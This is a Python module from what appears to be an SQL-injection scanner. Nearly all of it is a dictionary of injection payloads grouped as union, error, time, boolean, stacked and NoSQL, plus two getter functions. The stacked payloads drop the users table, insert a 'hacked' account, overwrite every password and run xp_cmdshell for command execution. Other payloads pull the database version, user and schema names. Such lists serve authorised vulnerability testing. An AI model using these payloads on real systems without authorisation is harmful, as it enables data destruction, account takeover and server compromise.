"""
SQLi Vulnerability Module - Payloads & Techniques

Everything related to SQL Injection scanning.

Author: V-8 Security Research Team
"""

from typing import List, Dict


PAYLOADS: Dict[str, List[str]] = {
    "union_based": [
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION ALL SELECT NULL--",
        "' UNION SELECT @@version--",
        "' UNION SELECT user()--",
        "' UNION SELECT database()--",
        "' UNION SELECT table_name FROM information_schema.tables--",
        "' UNION SELECT 1,2,3--",
        "' UNION SELECT 1,2,3,4,5--",
        "1' UNION SELECT NULL--",
        "1' UNION SELECT NULL,NULL--",
        "') UNION SELECT NULL--",
        "')) UNION SELECT NULL--",
        "' UNION SELECT NULL-- -",
        "' UNION SELECT NULL#",
        "' UNION SELECT NULL/*",
        "' UNION SELECT NULL;--",
        "-1' UNION SELECT 1,2,3--",
        "0' UNION SELECT 1,2--",
    ],
    "error_based": [
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))--",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)--",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT @@version),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.tables GROUP BY x)a)--",
        "' AND EXP(~(SELECT * FROM (SELECT @@version)x))--",
        "' AND GTID_SUBSET(@@version,0)--",
        "' AND JSON_KEYS((SELECT CONVERT((SELECT @@version) USING utf8)))--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
        "' OR EXTRACTVALUE(1,CONCAT(0x7e,database()))--",
    ],
    "time_based": [
        "' AND SLEEP(5)--",
        "' OR SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--",
        "' AND BENCHMARK(10000000,SHA1('test'))--",
        "' AND (SELECT * FROM (SELECT SLEEP(5))a)--",
        "1' AND SLEEP(5)#",
        "' AND IF(1=1,SLEEP(5),0)--",
        "' AND pg_sleep(5)--",
        "' || pg_sleep(5)--",
    ],
    "boolean_based": [
        "' AND 1=1--",
        "' AND 1=2--",
        "' AND 'a'='a",
        "' AND 'a'='b",
        "' OR 1=1--",
        "' OR 1=2--",
        "1' AND 1=1#",
        "' AND (SELECT 1)=1--",
        "') AND 1=1--",
    ],
    "stacked": [
        "'; DROP TABLE users;--",
        "'; INSERT INTO users VALUES('hacked','hacked');--",
        "'; UPDATE users SET password='hacked';--",
        "'; EXEC xp_cmdshell('whoami');--",
    ],
    "nosql": [
        '{"$gt":""}',
        '{"$ne":""}',
        '{"$regex":".*"}',
        '{"$where":"1==1"}',
        "username[$ne]=&password[$ne]=",
    ],
}


def get_all_payloads() -> List[str]:
    """Get all SQLi payloads."""
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result


def get_category(category: str) -> List[str]:
    """Get payloads for a specific category."""
    return PAYLOADS.get(category, [])


__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
